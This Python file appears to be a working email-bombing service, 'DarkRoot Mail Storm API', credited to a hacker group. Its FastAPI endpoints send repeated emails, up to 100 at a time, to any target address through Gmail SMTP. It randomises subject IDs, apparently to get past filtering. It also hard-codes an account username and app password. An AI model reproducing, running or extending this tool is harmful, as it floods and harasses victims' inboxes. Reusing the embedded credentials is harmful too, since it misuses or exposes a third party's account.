#!/usr/bin/env python3
"""
DarkRoot Mail Storm API v3.0
Cradite By: DarkNet Cyber Force BD
Author: TAMIM
"""

import os, random, time, asyncio
from fastapi import FastAPI, HTTPException, BackgroundTasks
from pydantic import BaseModel, Field, EmailStr
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import smtplib
import uvicorn

SMTP_CONFIG = {
    "host": "smtp.gmail.com",
    "port": 587,
    "username": "muslimcybersquad@gmail.com",
    "password": "erbd tqcs dcka bwkq",
}
MAX_EMAILS = 100

app = FastAPI(title="DarkRoot Mail Storm API", version="3.0")

class BombRequest(BaseModel):
    target_email: EmailStr
    subject: str = Field(..., min_length=1)
    body: str = Field(..., min_length=1)
    count: int = Field(default=10, ge=1, le=MAX_EMAILS)
    randomize_id: bool = Field(default=True)
    delay: float = Field(default=2.0, ge=0.5, le=10.0)

class BombResponse(BaseModel):
    status: str
    total_requested: int
    total_sent: int
    target: str
    message: str
    credit: str = "DarkNet Cyber Force BD"

class HealthResponse(BaseModel):
    status: str
    smtp_connected: bool
    version: str
    credit: str = "DarkNet Cyber Force BD"

def _create_smtp():
    s = smtplib.SMTP(SMTP_CONFIG["host"], SMTP_CONFIG["port"], timeout=10)
    s.starttls()
    s.login(SMTP_CONFIG["username"], SMTP_CONFIG["password"])
    return s

def _send_one(server, to, subject, body):
    try:
        msg = MIMEMultipart()
        msg["From"] = SMTP_CONFIG["username"]
        msg["To"] = to
        msg["Subject"] = subject
        msg.attach(MIMEText(body, "plain"))
        server.sendmail(SMTP_CONFIG["username"], to, msg.as_string())
        return True
    except:
        return False

@app.get("/health", response_model=HealthResponse)
async def health_check():
    try:
        s = _create_smtp(); s.quit()
        return HealthResponse(status="ok", smtp_connected=True, version="3.0")
    except:
        return HealthResponse(status="degraded", smtp_connected=False, version="3.0")

@app.post("/bomb", response_model=BombResponse)
async def email_bomb(payload: BombRequest, bg: BackgroundTasks):
    try:
        s = _create_smtp(); s.quit()
    except Exception as e:
        raise HTTPException(503, detail=f"SMTP failed: {e}")
    bg.add_task(_run_bomb, payload.target_email, payload.subject, payload.body, payload.count, payload.randomize_id, payload.delay)
    return BombResponse(status="started", total_requested=payload.count, total_sent=0, target=payload.target_email, message=f"Bomb started — {payload.count} emails to {payload.target_email}")

@app.post("/bomb/sync", response_model=BombResponse)
async def bomb_sync(payload: BombRequest):
    try:
        server = _create_smtp()
    except Exception as e:
        raise HTTPException(503, detail=f"SMTP failed: {e}")
    sent = _run_sync(server, payload.target_email, payload.subject, payload.body, payload.count, payload.randomize_id, payload.delay)
    return BombResponse(status="completed", total_requested=payload.count, total_sent=sent, target=payload.target_email, message=f"Sent {sent}/{payload.count} emails")

async def _run_bomb(target, subject, body, count, randomize, delay):
    loop = asyncio.get_event_loop()
    await loop.run_in_executor(None, _run_sync, None, target, subject, body, count, randomize, delay)

def _run_sync(server, target, subject, body, count, randomize, delay):
    close = False
    if server is None:
        server = _create_smtp(); close = True
    success = 0
    try:
        for i in range(1, count + 1):
            sub = f"{subject} - ID:{random.randint(10000,99999)}" if randomize else subject
            if _send_one(server, target, sub, body): success += 1
            if i < count: time.sleep(delay)
    finally:
        if close:
            try: server.quit()
            except: pass
    return success

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8000))
    uvicorn.run(app, host="0.0.0.0", port=port, log_level="info")